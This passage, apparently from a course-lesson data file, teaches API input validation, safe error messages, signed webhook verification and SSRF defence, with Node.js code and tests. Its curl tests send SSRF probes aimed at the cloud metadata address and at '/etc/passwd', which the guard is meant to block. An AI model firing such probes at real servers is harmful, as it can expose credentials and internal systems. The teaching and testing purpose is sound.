      'Good validation is an **allowlist**, not a denylist. Say what is allowed (this set of keys, this id format, an integer 1 to 5, a string of at most 2,000 characters, at most 6 photo ids) and reject everything else. Denylists ("strip `<script>`", "block `../`") always miss an encoding. Schema libraries such as Zod, Valibot or JSON Schema validators make this declarative, but the principles are the same by hand. Enforce **size limits at every layer**: a maximum request body before you parse JSON (an unbounded `JSON.parse` on a 500 MB body is a denial of service), maximum array lengths, string lengths, page sizes (week 3), and upload sizes. Validation is not the same as output encoding: you still parameterise SQL and escape HTML on output (week 43), because valid input can still be dangerous in another context.',
      '**Mass assignment** is what happens when you copy request fields straight into a model: `db.users.update(id, req.body)` or `{ ...req.body, ownerId }` in the wrong order. An attacker adds `role: "admin"`, `verified: true`, `tenantId: "other"` or `priceCents: 0`, and your ORM obligingly saves it. The fix is to build the object you persist from **named, validated fields only**, and to take identity-bearing fields (`authorId`, `tenantId`, `userId`) from the **session**, never the body. Rejecting unknown keys with a 400, rather than silently dropping them, also catches client bugs early.',
      '**Error messages** should help a legitimate client fix its own input and tell an attacker nothing else. Return precise messages for validation errors ("rating must be 1-5"), a single generic answer for authorisation (return 404 for "exists but not yours" so ids cannot be probed, as in S3), and an opaque `errorId` for unexpected failures, with the stack trace, SQL and internal hostnames written only to logs. Classic leaks: a database constraint name that confirms an email is registered, a stack trace showing framework versions, a connection error revealing an internal IP, and login endpoints that distinguish "no such user" from "wrong password".',
      '**Abuse limits** are part of the API contract. Week 38 built the token bucket; here the question is what to key it on. Per **user** (or API key) limits stop one account from hammering you; per **IP** limits protect unauthenticated endpoints like login, sign-up and password reset, where there is no user yet; and **per-resource** limits ("5 review submissions per café per user per day") stop targeted abuse. Expensive operations, such as sending email or SMS, fetching URLs, or generating images, deserve their own, much tighter budget, because each call costs you money.',
      'A **webhook** is someone else calling your API to say something happened ("payment succeeded for booking b_42"). Anyone who finds the URL can call it too, so the sender signs each request. The common scheme (Stripe\'s is the best-known example) is a header like `t=1700000000,v1=<hex>` where `v1 = HMAC-SHA256(secret, t + "." + rawBody)`. You recompute the HMAC over the **raw bytes** (not re-serialised JSON, which may reorder keys or change whitespace) and compare with `crypto.timingSafeEqual`, because `===` can return early at the first differing byte and leak, over many attempts, how much of a guess was right. Including `t` in the signed payload and rejecting timestamps more than about 5 minutes from now limits **replay**: a captured request cannot be resent next week, and changing `t` breaks the signature.',
      'Signatures prove origin, not uniqueness. Within the tolerance window, and because providers **retry** deliveries (at-least-once, exactly like the queues in week 10), you will receive the same event more than once. So processing must be **idempotent** (week 34): record the event id with a unique constraint in the same transaction as the side effect (in a real system, a `processed_events` table rather than an in-memory map), acknowledge duplicates with a 200 so the sender stops retrying, and keep the handler fast, enqueueing slow work. Return a non-2xx only when you want a retry. Support two secrets during rotation so you can roll the signing secret without downtime.',
      '**Server-side request forgery (SSRF)** appears whenever your server fetches a URL that the user chose: link previews in reviews, "add café photo by URL", import-from-URL, webhooks you send to customer-supplied URLs. Your server sits inside your network, so it can reach things the attacker cannot: `127.0.0.1` admin ports, a Redis on `10.0.3.17`, and above all the **cloud metadata service** at `169.254.169.254`, which on many cloud platforms hands out temporary credentials for the instance\'s role. A preview feature that returns the fetched page\'s title or an error message can leak those responses, and even "blind" SSRF lets an attacker port-scan your network.',
      'Defending SSRF properly takes several layers, because each naive check has a bypass. Allow only `http`/`https` and ports 80/443. Parse with the WHATWG `URL` parser, which normalises tricks such as `http://2130706433/` and `http://0x7f000001/` to `127.0.0.1`, then check literal IPs. For hostnames, **resolve then check every address** against private, loopback, link-local, CGNAT, multicast, unique-local IPv6 and IPv4-mapped IPv6 ranges, and then **connect to the address you checked**. Checking with one DNS lookup and then letting the HTTP client do its own lookup is a time-of-check/time-of-use gap that **DNS rebinding** exploits (the attacker\'s DNS answers with a public IP the first time and `127.0.0.1` the second). In Node, passing a custom `lookup` function to `http.get` makes the validation happen inside the socket\'s own resolution. **Redirects** are new URLs: follow them manually with a hop limit and validate each one. Add timeouts and response size caps, return the same generic error for "blocked" and "unreachable", and, where you can, run the fetcher in an isolated network segment with egress rules, which is the defence that still works when the code has a bug.',
    ],
    examples: [
      {
        language: 'ts',
        title: 'Boundary validation with an allowlist, and no mass assignment',
        code: "// Boundary validation for NearBrew \"create review\": allowlist + types + sizes, then\n// build the domain object from validated fields only (no mass assignment).\ntype ReviewInput = { cafeId: string; rating: 1 | 2 | 3 | 4 | 5; text: string; photoIds: string[] };\n\nconst ALLOWED_KEYS = new Set(['cafeId', 'rating', 'text', 'photoIds']);\n\nexport function parseReviewInput(body: unknown): { ok: true; value: ReviewInput } | { ok: false; error: string } {\n  if (typeof body !== 'object' || body === null || Array.isArray(body)) return { ok: false, error: 'body must be an object' };\n  const b = body as Record<string, unknown>;\n  const unknownKeys = Object.keys(b).filter((k) => !ALLOWED_KEYS.has(k));\n  if (unknownKeys.length) return { ok: false, error: `unknown fields: ${unknownKeys.join(', ')}` }; // rejects userId, verified, likes...\n  if (typeof b.cafeId !== 'string' || !/^cafe_[a-z0-9]{8,32}$/.test(b.cafeId)) return { ok: false, error: 'invalid cafeId' };\n  if (!Number.isInteger(b.rating) || (b.rating as number) < 1 || (b.rating as number) > 5) return { ok: false, error: 'rating must be 1-5' };\n  if (typeof b.text !== 'string' || b.text.length > 2000) return { ok: false, error: 'text must be at most 2000 characters' };\n  if (!Array.isArray(b.photoIds) || b.photoIds.length > 6 || !b.photoIds.every((p) => typeof p === 'string' && /^ph_[a-z0-9]{8,32}$/.test(p)))\n    return { ok: false, error: 'photoIds must be up to 6 photo ids' };\n  return { ok: true, value: { cafeId: b.cafeId, rating: b.rating as ReviewInput['rating'], text: b.text.trim(), photoIds: b.photoIds as string[] } };\n}\n\n// In the handler: the author comes from the SESSION, never from the body.\n//   const parsed = parseReviewInput(await readJson(req, { maxBytes: 16_384 }));\n//   if (!parsed.ok) return reply(400, { error: parsed.error });\n//   await db.reviews.insert({ ...parsed.value, authorId: session.userId, status: 'pending' });",
      },
      {
        language: 'ts',
        title: 'Errors that help clients without helping attackers',
        code: "// Errors: specific for the client where it helps them fix THEIR input,\n// generic for everything else. Details go to logs with a correlation id.\nimport { randomUUID } from 'node:crypto';\n\nexport function toHttpError(err: unknown, log: (msg: string, ctx: object) => void) {\n  if (err instanceof ValidationError) return { status: 400, body: { error: err.message } };\n  if (err instanceof NotFoundOrForbidden) return { status: 404, body: { error: 'not found' } }; // same answer for \"exists but not yours\"\n  const errorId = randomUUID();\n  log('unhandled error', { errorId, err }); // stack trace, SQL, hostnames stay server-side\n  return { status: 500, body: { error: 'something went wrong', errorId } };\n}\n\n// BAD (seen in real APIs):\n//   { \"error\": \"duplicate key value violates unique constraint \\\"users_email_key\\\"\" }   -> account enumeration\n//   { \"error\": \"connect ECONNREFUSED 10.0.3.17:5432\", \"stack\": \"...\" }               -> internal topology\n//   POST /login -> \"no such user\" vs \"wrong password\"                                 -> username oracle\n\nclass ValidationError extends Error {}\nclass NotFoundOrForbidden extends Error {}\nexport { ValidationError, NotFoundOrForbidden };",
      },
      {
        language: 'js',
        title: 'Hand-written private-range checks for the SSRF guard (ipcheck.mjs)',
        code: "// ipcheck.mjs \u2014 hand-written private/reserved range checks (no dependencies).\nimport net from 'node:net';\n\nfunction ipv4ToInt(ip) {\n  return ip.split('.').reduce((acc, octet) => (acc << 8) + Number(octet), 0) >>> 0;\n}\n\nfunction inCidr4(ip, base, bits) {\n  const mask = bits === 0 ? 0 : (~0 << (32 - bits)) >>> 0;\n  return (ipv4ToInt(ip) & mask) === (ipv4ToInt(base) & mask);\n}\n\nconst BLOCKED_V4 = [\n  ['0.0.0.0', 8],        // \"this network\"; 0.0.0.0 reaches localhost on many systems\n  ['10.0.0.0', 8],       // private\n  ['100.64.0.0', 10],    // carrier-grade NAT\n  ['127.0.0.0', 8],      // loopback\n  ['169.254.0.0', 16],   // link-local, includes cloud metadata 169.254.169.254\n  ['172.16.0.0', 12],    // private\n  ['192.168.0.0', 16],   // private\n  ['224.0.0.0', 4],      // multicast\n  ['240.0.0.0', 4],      // reserved + broadcast\n];\n\n/** Expand an IPv6 string to 8 16-bit groups. Assumes net.isIPv6(ip) is true. */\nfunction ipv6Groups(ip) {\n  let s = ip.toLowerCase().split('%')[0]; // drop zone id\n  // Embedded IPv4 tail (e.g. ::ffff:127.0.0.1) -> two hex groups.\n  const v4 = s.match(/(\\d+\\.\\d+\\.\\d+\\.\\d+)$/);\n  if (v4) {\n    const n = ipv4ToInt(v4[1]);\n    s = s.slice(0, -v4[1].length) + ((n >>> 16).toString(16)) + ':' + ((n & 0xffff).toString(16));\n  }\n  const [head, tail] = s.split('::');\n  const h = head ? head.split(':') : [];\n  const t = tail !== undefined && tail !== '' ? tail.split(':') : [];\n  const fill = s.includes('::') ? Array(8 - h.length - t.length).fill('0') : [];\n  return [...h, ...fill, ...t].map((g) => parseInt(g, 16));\n}\n\nexport function isBlockedAddress(ip) {\n  const family = net.isIP(ip);\n  if (family === 4) return BLOCKED_V4.some(([base, bits]) => inCidr4(ip, base, bits));\n  if (family === 6) {\n    const g = ipv6Groups(ip);\n    if (g.every((x) => x === 0)) return true;                              // ::\n    if (g.slice(0, 7).every((x) => x === 0) && g[7] === 1) return true;   // ::1 loopback\n    if ((g[0] & 0xfe00) === 0xfc00) return true;                          // fc00::/7 unique local\n    if ((g[0] & 0xffc0) === 0xfe80) return true;                          // fe80::/10 link-local\n    if ((g[0] & 0xff00) === 0xff00) return true;                          // ff00::/8 multicast\n    // IPv4-mapped (::ffff:a.b.c.d): judge the embedded IPv4 address.\n    if (g.slice(0, 5).every((x) => x === 0) && g[5] === 0xffff) {\n      const v4 = [g[6] >> 8, g[6] & 255, g[7] >> 8, g[7] & 255].join('.');\n      return isBlockedAddress(v4);\n    }\n    return false;\n  }\n  return true; // not an IP at all: refuse\n}",
      },
    ],
    keyTakeaways: [
      'Validate once at the trust boundary with allowlists, types and size limits; build persisted objects from named fields and take identity from the session.',
      'Error responses are specific for input mistakes, uniform for authorisation, and opaque (with an error id) for everything else.',
      'Rate-limit per user, per IP for unauthenticated routes, and tightly on expensive actions.',
      'Webhooks: HMAC over the raw body plus timestamp, timingSafeEqual, a tolerance of about 5 minutes, and idempotent processing keyed on the event id.',
      'SSRF: allow only http/https on standard ports, check every resolved address, connect to the address you checked, re-validate each redirect, and cap time and size.',
    ],
    prerequisites: [
      'Week 3 (REST API design), week 10 (queues, at-least-once delivery), week 34 (retries and idempotency), week 38 (rate limiting), week 43 (OWASP Top 10, injection)',
      'Lesson S3 (authorization, IDOR) of this module',
      'Node 22 (uses node:test, global fetch, node:crypto, node:dns) and curl',
    ],
    prerequisiteWeeks: [3, 10, 34, 38, 43],
    resources: [
      {
        title: 'OWASP Server-Side Request Forgery Prevention Cheat Sheet',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read the two cases (allowlist of known destinations vs arbitrary URLs) and the network-layer defences. Note what it says about DNS rebinding and redirects.',
        minutes: 12,
      },
      {
        title: 'OWASP Input Validation Cheat Sheet',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read the sections on allowlisting vs denylisting and on syntactic vs semantic validation.',
        minutes: 8,
      },
      {
        title: 'OWASP Mass Assignment Cheat Sheet',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Skim the example and the general solutions (allowlist binding, DTOs).',
        minutes: 4,
        verify: true,
      },
      {
        title: 'Node.js docs: crypto (createHmac, timingSafeEqual)',
        url: 'https://nodejs.org/api/crypto.html',
        kind: 'docs',
        note: 'Find `crypto.timingSafeEqual(a, b)` and note that it throws if the lengths differ, which is why the exercise checks length first.',
        minutes: 3,
      },
      {
        title: 'Node.js docs: dns (dns.lookup vs dns.resolve)',
        url: 'https://nodejs.org/api/dns.html',
        kind: 'docs',
        note: 'Read the implementation considerations: `dns.lookup` uses the OS resolver (including /etc/hosts) like the HTTP client does, which is why the guard uses it.',
        minutes: 3,
      },
      {
        title: 'Stripe docs: Webhooks (verifying signatures)',
        url: 'https://docs.stripe.com/webhooks',
        kind: 'docs',
        note: 'Read the signature verification and replay-prevention parts to see the production version of the scheme you implement.',
        minutes: 5,
        verify: true,
      },
    ],
    exercise: {
      title: 'A signed webhook receiver and an SSRF-safe link preview, with tests',
      scenario:
        'Two features for NearBrew and its booking side. First, the payments provider calls `POST /webhooks/payments` when a table-booking deposit succeeds, and a forged or replayed call would confirm a booking for free. Second, reviews can include a link, and NearBrew shows a preview (page title) fetched server-side, which must never fetch internal addresses, including the cloud metadata IP.',
      setup: [
        'Node 22 and curl. No npm packages: everything uses `node:http`, `node:https`, `node:crypto`, `node:dns`, `node:net` and `node:test`.',
        'Create a folder such as `~/nearbrew-api-lab` and, inside it, `webhook/` and `ssrf/` folders. Use `.mjs` files so ES modules work without a package.json.',
      ],
      steps: [
        'Write `webhook/webhook.mjs` yourself first: a `sign(secret, rawBody, t)` helper (used only by tests and a fake sender), and `verify(secret, rawBody, header, now)` that parses `t=...,v1=...`, rejects malformed headers, rejects timestamps more than 300 seconds from `now`, computes `HMAC-SHA256(secret, t + "." + rawBody)` and compares with `crypto.timingSafeEqual` (after a length check). Return a reason string for logs. Compare with the starter afterwards.',
        'Add the HTTP server in the same file: cap the body at 64 KB, verify the signature over the raw bytes **before** `JSON.parse`, require a string `id`, and use a seen-event store so a duplicate gets `200 {status: "duplicate"}` without reprocessing. Log only the rejection reason, never the secret or the body.',
        'Add `webhook/webhook.test.mjs` and run `node --test webhook/`. Cover: valid passes; tampered body fails; wrong secret fails; timestamp 301 seconds old fails; changing `t` without re-signing fails; malformed and short signatures fail without throwing; and a replayed delivery is acknowledged but processed once.',
        'Run the server with `WEBHOOK_SECRET=whsec_lab node webhook/webhook.mjs` and send a request with curl: generate a header with `node -e` that imports `sign`, then try the same curl with one character of the body changed. Confirm 200 then 400.',
        'Write `ssrf/ipcheck.mjs` by hand: `isBlockedAddress(ip)` for IPv4 `0/8, 10/8, 100.64/10, 127/8, 169.254/16, 172.16/12, 192.168/16, 224/4, 240/4` and IPv6 `::`, `::1`, `fc00::/7`, `fe80::/10`, `ff00::/8`, and IPv4-mapped `::ffff:a.b.c.d` (judged by the embedded IPv4). Non-IP input must be blocked. Run `node --test ssrf/ipcheck.test.mjs`, including edge cases like `172.15.255.255` (allowed) and `172.32.0.1` (allowed).',
        'Write `ssrf/preview.mjs`: parse with `new URL`, allow only http/https on 80/443, reject credentials in URLs, block literal IPs, and do the DNS check inside a custom `lookup` passed to `http.get`/`https.get` so the checked address is the connected address. Follow redirects manually (maximum 3), re-validating each `Location`. Cap the response at 512 KB and the time at 5 seconds, and return one generic error message for every failure.',
        'Test with curl against the production policy (`node ssrf/preview.mjs`): `http://127.0.0.1/`, `http://[::1]/`, `http://169.254.169.254/latest/meta-data/`, `file:///etc/passwd`, `http://2130706433/` and `http://0x7f000001/` must all return the generic error, and the server log should show why.',
        'Exercise the DNS and redirect guards locally with lab mode: start `node ssrf/internal.mjs` (fake internal services on port 9999), then `PREVIEW_LAB=1 node ssrf/preview.mjs`, which treats only the literal host `127.0.0.1` as public. Confirm `http://127.0.0.1:9999/` previews ("Blue Door Coffee"), `http://127.0.0.1:9999/hop` (a redirect to `127.0.0.2`) is blocked at the redirect, and `http://localhost:9999/admin` is blocked by the DNS guard.',
        'Write down two SSRF bypasses your code defends against and one it does not (for example, an allowed public host that is itself an open proxy, or a host whose DNS answer changes between two separate requests), and the network-level control that would cover the gap.',
      ],
      starter: [
        { language: 'js', title: 'webhook/webhook.mjs', code: "// webhook.mjs \u2014 verify `t=<unix>,v1=<hex>` HMAC-SHA256 signatures.\nimport { createHmac, timingSafeEqual } from 'node:crypto';\nimport http from 'node:http';\n\nexport const TOLERANCE_SECONDS = 5 * 60;\n\nexport function sign(secret, rawBody, t = Math.floor(Date.now() / 1000)) {\n  const v1 = createHmac('sha256', secret).update(`${t}.${rawBody}`).digest('hex');\n  return `t=${t},v1=${v1}`;\n}\n\nfunction parseHeader(header) {\n  const out = { t: NaN, v1: [] };\n  for (const part of String(header ?? '').split(',')) {\n    const [k, v] = part.trim().split('=', 2);\n    if (k === 't') out.t = Number(v);\n    if (k === 'v1' && v) out.v1.push(v);\n  }\n  return out;\n}\n\n/** Returns null when valid, or a short reason string (for logs, not the client). */\nexport function verify(secret, rawBody, header, nowSeconds = Math.floor(Date.now() / 1000)) {\n  const { t, v1 } = parseHeader(header);\n  if (!Number.isInteger(t) || v1.length === 0) return 'malformed-header';\n  if (Math.abs(nowSeconds - t) > TOLERANCE_SECONDS) return 'timestamp-outside-tolerance';\n  const expected = createHmac('sha256', secret).update(`${t}.${rawBody}`).digest();\n  const ok = v1.some((hex) => {\n    const given = Buffer.from(hex, 'hex');\n    // timingSafeEqual throws on length mismatch, so check length first.\n    return given.length === expected.length && timingSafeEqual(given, expected);\n  });\n  return ok ? null : 'bad-signature';\n}\n\n/** In-memory replay/idempotency guard. In production: a DB unique constraint on event id. */\nexport function createSeenStore(ttlMs = TOLERANCE_SECONDS * 2 * 1000) {\n  const seen = new Map();\n  return {\n    firstTime(id, now = Date.now()) {\n      for (const [k, exp] of seen) if (exp < now) seen.delete(k);\n      if (seen.has(id)) return false;\n      seen.set(id, now + ttlMs);\n      return true;\n    },\n  };\n}\n\nconst MAX_BODY = 64 * 1024;\n\nexport function createServer({ secret, onEvent = () => {} }) {\n  const seen = createSeenStore();\n  return http.createServer((req, res) => {\n    if (req.method !== 'POST' || req.url !== '/webhooks/payments') {\n      res.writeHead(404).end();\n      return;\n    }\n    const chunks = [];\n    let size = 0;\n    req.on('data', (c) => {\n      size += c.length;\n      if (size > MAX_BODY) {\n        res.writeHead(413).end();\n        req.destroy();\n        return;\n      }\n      chunks.push(c);\n    });\n    req.on('end', () => {\n      if (res.writableEnded) return;\n      const raw = Buffer.concat(chunks).toString('utf8'); // verify the RAW bytes, before JSON.parse\n      const reason = verify(secret, raw, req.headers['nearbrew-signature']);\n      if (reason) {\n        console.warn('webhook rejected', { reason }); // never log the secret or full body\n        res.writeHead(400, { 'content-type': 'application/json' }).end('{\"error\":\"invalid signature\"}');\n        return;\n      }\n      let event;\n      try {\n        event = JSON.parse(raw);\n      } catch {\n        res.writeHead(400).end();\n        return;\n      }\n      if (typeof event?.id !== 'string') {\n        res.writeHead(400).end();\n        return;\n      }\n      if (!seen.firstTime(event.id)) {\n        res.writeHead(200, { 'content-type': 'application/json' }).end('{\"status\":\"duplicate\"}');\n        return;\n      }\n      onEvent(event);\n      res.writeHead(200, { 'content-type': 'application/json' }).end('{\"status\":\"processed\"}');\n    });\n  });\n}\n\nif (import.meta.url === `file://${process.argv[1]}`) {\n  const secret = process.env.WEBHOOK_SECRET;\n  if (!secret) throw new Error('Set WEBHOOK_SECRET');\n  createServer({ secret, onEvent: (e) => console.log('processing', e.type, e.id) }).listen(8787, () =>\n    console.log('listening on http://localhost:8787/webhooks/payments'),\n  );\n}" },
        { language: 'js', title: 'webhook/webhook.test.mjs (node --test)', code: "// node --test webhook.test.mjs\nimport test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { sign, verify, createServer } from './webhook.mjs';\n\nconst SECRET = 'whsec_test_only_not_real';\nconst body = JSON.stringify({ id: 'evt_1', type: 'payment.succeeded', bookingId: 'b_42' });\nconst now = 1_700_000_000;\n\ntest('valid signature passes', () => {\n  assert.equal(verify(SECRET, body, sign(SECRET, body, now), now), null);\n});\n\ntest('tampered body fails', () => {\n  const header = sign(SECRET, body, now);\n  const tampered = body.replace('b_42', 'b_43');\n  assert.equal(verify(SECRET, tampered, header, now), 'bad-signature');\n});\n\ntest('wrong secret fails', () => {\n  assert.equal(verify(SECRET, body, sign('other', body, now), now), 'bad-signature');\n});\n\ntest('timestamp older than 5 minutes fails even with a valid signature', () => {\n  const header = sign(SECRET, body, now - 301);\n  assert.equal(verify(SECRET, body, header, now), 'timestamp-outside-tolerance');\n});\n\ntest('changing t without re-signing fails', () => {\n  const header = sign(SECRET, body, now - 1000).replace(`t=${now - 1000}`, `t=${now}`);\n  assert.equal(verify(SECRET, body, header, now), 'bad-signature');\n});\n\ntest('malformed and short signatures fail without throwing', () => {\n  assert.equal(verify(SECRET, body, undefined, now), 'malformed-header');\n  assert.equal(verify(SECRET, body, `t=${now},v1=abcd`, now), 'bad-signature');\n});\n\ntest('replayed event is acknowledged but processed once', async () => {\n  const processed = [];\n  const server = createServer({ secret: SECRET, onEvent: (e) => processed.push(e.id) });\n  await new Promise((r) => server.listen(0, r));\n  const url = `http://localhost:${server.address().port}/webhooks/payments`;\n  const headers = { 'nearbrew-signature': sign(SECRET, body), 'content-type': 'application/json' };\n  const first = await fetch(url, { method: 'POST', headers, body });\n  const second = await fetch(url, { method: 'POST', headers, body });\n  assert.equal(first.status, 200);\n  assert.equal(second.status, 200);\n  assert.deepEqual(await second.json(), { status: 'duplicate' });\n  assert.deepEqual(processed, ['evt_1']);\n  server.close();\n});" },
        { language: 'js', title: 'ssrf/ipcheck.test.mjs', code: "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { isBlockedAddress } from './ipcheck.mjs';\n\nconst blocked = ['10.1.2.3', '172.16.0.1', '172.31.255.255', '192.168.1.10', '127.0.0.1', '127.8.8.8',\n  '169.254.169.254', '0.0.0.0', '::1', '::', 'fc00::1', 'fd12:3456::1', 'fe80::1', '::ffff:127.0.0.1',\n  '::ffff:169.254.169.254', '0:0:0:0:0:0:0:1', 'not-an-ip'];\nconst allowed = ['8.8.8.8', '172.15.255.255', '172.32.0.1', '192.169.0.1', '1.1.1.1', '2606:4700:4700::1111', '::ffff:8.8.8.8'];\n\nfor (const ip of blocked) test(`blocks ${ip}`, () => assert.equal(isBlockedAddress(ip), true));\nfor (const ip of allowed) test(`allows ${ip}`, () => assert.equal(isBlockedAddress(ip), false));" },
        { language: 'js', title: 'ssrf/preview.mjs: SSRF-guarded link preview', code: "// preview.mjs \u2014 GET /preview?url=... returns { url, title } for a public web page.\nimport http from 'node:http';\nimport https from 'node:https';\nimport dns from 'node:dns';\nimport { isBlockedAddress } from './ipcheck.mjs';\n\nconst MAX_REDIRECTS = 3;\nconst MAX_BYTES = 512 * 1024;\nconst TIMEOUT_MS = 5000;\n\nclass BlockedError extends Error {}\n\n/**\n * Custom DNS lookup used AT CONNECT TIME. Validating inside the socket's own\n * lookup means the address we check is the address we connect to, which defeats\n * DNS rebinding (resolve-then-connect, with no gap between the two).\n */\nconst makeGuardedLookup = (isBlocked) => (hostname, options, callback) => {\n  dns.lookup(hostname, { all: true }, (err, addresses) => {\n    if (err) return callback(err);\n    // Refuse if ANY resolved address is internal: attackers publish mixed A records.\n    if (addresses.some((a) => isBlocked(a.address))) {\n      return callback(new BlockedError(`blocked address for ${hostname}`));\n    }\n    if (options && options.all) return callback(null, addresses);\n    callback(null, addresses[0].address, addresses[0].family);\n  });\n};\n\nfunction fetchOnce(target, lookup) {\n  return new Promise((resolve, reject) => {\n    const lib = target.protocol === 'https:' ? https : http;\n    const req = lib.get(\n      target,\n      { lookup, timeout: TIMEOUT_MS, headers: { 'user-agent': 'NearBrewPreview/1.0' } },\n      (res) => {\n        const chunks = [];\n        let size = 0;\n        res.on('data', (c) => {\n          size += c.length;\n          if (size > MAX_BYTES) req.destroy(new Error('response too large'));\n          else chunks.push(c);\n        });\n        res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString('utf8') }));\n        res.on('error', reject);\n      },\n    );\n    req.on('timeout', () => req.destroy(new Error('timeout')));\n    req.on('error', reject);\n  });\n}\n\nfunction parseTarget(raw, { isBlockedLiteral, allowedPorts }) {\n  let u;\n  try {\n    u = new URL(raw);\n  } catch {\n    throw new BlockedError('not a URL');\n  }\n  if (u.protocol !== 'http:' && u.protocol !== 'https:') throw new BlockedError('scheme not allowed');\n  if (u.username || u.password) throw new BlockedError('credentials in URL not allowed');\n  if (u.port && !allowedPorts.includes(u.port)) throw new BlockedError('port not allowed');\n  // Literal IPs skip DNS, so check them here too (URL keeps IPv6 in brackets).\n  const host = u.hostname.replace(/^\\[|\\]$/g, '');\n  if (/^[\\d.]+$/.test(host) || host.includes(':')) {\n    if (isBlockedLiteral(host)) throw new BlockedError('blocked literal address');\n  }\n  return u;\n}\n\nexport async function preview(rawUrl, opts = {}) {\n  const policy = {\n    isBlockedLiteral: opts.isBlockedLiteral ?? isBlockedAddress,\n    allowedPorts: opts.allowedPorts ?? ['80', '443'],\n  };\n  const lookup = makeGuardedLookup(isBlockedAddress); // DNS answers always get the strict check\n  let target = parseTarget(rawUrl, policy);\n  for (let hop = 0; hop <= MAX_REDIRECTS; hop++) {\n    const res = await fetchOnce(target, lookup);\n    if (res.status >= 300 && res.status < 400 && res.headers.location) {\n      // Every redirect hop is a brand-new untrusted URL: re-validate it.\n      target = parseTarget(new URL(res.headers.location, target).toString(), policy);\n      continue;\n    }\n    const title = res.body.match(/<title[^>]*>([^<]{0,200})<\\/title>/i)?.[1]?.trim() ?? null;\n    return { url: target.toString(), status: res.status, title };\n  }\n  throw new BlockedError('too many redirects');\n}\n\nif (import.meta.url === `file://${process.argv[1]}`) {\n  // LAB MODE ONLY: lets you exercise the DNS + redirect guards against local servers.\n  // PREVIEW_LAB=1 treats the LITERAL URL host 127.0.0.1 as \"the public internet\" and allows\n  // port 9999. Hostnames that resolve via DNS still get the strict check.\n  const lab = process.env.PREVIEW_LAB === '1';\n  const opts = lab\n    ? { isBlockedLiteral: (ip) => ip !== '127.0.0.1' && isBlockedAddress(ip), allowedPorts: ['80', '443', '9999'] }\n    : {};\n  http\n    .createServer(async (req, res) => {\n      const u = new URL(req.url, 'http://localhost');\n      if (u.pathname !== '/preview') return res.writeHead(404).end();\n      try {\n        const result = await preview(u.searchParams.get('url') ?? '', opts);\n        res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify(result));\n      } catch (e) {\n        const blocked = e instanceof BlockedError;\n        console.warn('preview failed', { reason: e.message });\n        // Same generic message for blocked and unreachable: don't build a port scanner for attackers.\n        res.writeHead(blocked ? 400 : 502, { 'content-type': 'application/json' })\n          .end(JSON.stringify({ error: 'could not preview that URL' }));\n      }\n    })\n    .listen(8788, () => console.log(`preview on http://localhost:8788/preview?url=... lab=${lab}`));\n}" },
        { language: 'js', title: 'ssrf/internal.mjs: fake internal services for lab mode', code: "// internal.mjs \u2014 pretend internal services, all on loopback port 9999.\nimport http from 'node:http';\nhttp.createServer((req, res) => {\n  if (req.url === '/hop') { res.writeHead(302, { location: 'http://127.0.0.2:9999/admin' }); return res.end(); }\n  if (req.url === '/admin') return res.end('<title>INTERNAL ADMIN - should never be previewed</title>');\n  res.end('<title>Blue Door Coffee</title>');\n}).listen(9999, '0.0.0.0', () => console.log('internal on :9999'));" },
        {
          language: 'bash',
          title: 'curl commands',
          code: "# Webhook: sign a body and send it (server: WEBHOOK_SECRET=whsec_lab node webhook/webhook.mjs)\nBODY='{\"id\":\"evt_100\",\"type\":\"payment.succeeded\",\"bookingId\":\"b_42\"}'\nSIG=$(node -e \"import('./webhook/webhook.mjs').then(m => console.log(m.sign('whsec_lab', process.argv[1])))\" \"$BODY\")\ncurl -i -X POST localhost:8787/webhooks/payments -H \"nearbrew-signature: $SIG\" -d \"$BODY\"   # 200 processed\ncurl -i -X POST localhost:8787/webhooks/payments -H \"nearbrew-signature: $SIG\" -d \"$BODY\"   # 200 duplicate\ncurl -i -X POST localhost:8787/webhooks/payments -H \"nearbrew-signature: $SIG\" -d \"${BODY/b_42/b_43}\"  # 400\n\n# Preview: URL-encode the target\np() { curl -s \"localhost:8788/preview?url=$(node -p 'encodeURIComponent(process.argv[1])' \"$1\")\"; echo \"  <- $1\"; }\np 'http://169.254.169.254/latest/meta-data/'\np 'http://2130706433/'\np 'file:///etc/passwd'\n# lab mode (PREVIEW_LAB=1, internal.mjs running):\np 'http://127.0.0.1:9999/'\np 'http://127.0.0.1:9999/hop'\np 'http://localhost:9999/admin'",
        },
      ],
      expected: [
        '`node --test webhook/` reports 7 passing tests; `node --test ssrf/ipcheck.test.mjs` reports 24 passing tests.',
        'With curl, the first signed delivery returns `{"status":"processed"}`, the identical second one `{"status":"duplicate"}`, and the tampered body a 400 with `invalid signature`.',
        'In production mode every internal, metadata, decimal/hex-encoded and non-http URL returns `{"error":"could not preview that URL"}`, and the server log shows the specific reason (`blocked literal address`, `scheme not allowed`, `port not allowed`).',
        'In lab mode, `http://127.0.0.1:9999/` returns the title `Blue Door Coffee`; the redirect to `127.0.0.2` and `localhost` are both blocked, the latter with `blocked address for localhost` in the log.',
      ],
      hints: [
        '`crypto.timingSafeEqual` throws a RangeError when buffer lengths differ; compare lengths first (the length is not secret) and decode the hex header with `Buffer.from(hex, "hex")`.',
        'Collect `req.on("data")` chunks into a Buffer and verify that exact string. Express users: the equivalent is `express.raw({ type: "application/json" })` on the webhook route only, because `express.json()` throws away the raw bytes.',
        'Node skips the custom `lookup` when the URL host is already an IP literal, which is why literal IPs must be checked separately in `parseTarget`.',
        'The WHATWG URL parser normalises `http://2130706433/` and `http://0x7f000001/` to `127.0.0.1`, so check `u.hostname` after parsing, never the raw string.',
      ],
      verification: [
        'All node:test suites pass, and you have broken each guard once (for example replace `timingSafeEqual` with a check that always returns true, or remove `169.254.0.0/16`) and watched a test or curl call fail.',
        'Your webhook verifies the raw body before parsing and has a test proving a replay is processed once.',
        'Your preview endpoint blocks the metadata IP, loopback in decimal and hex forms, a redirect to an internal address, and a hostname that resolves internally.',
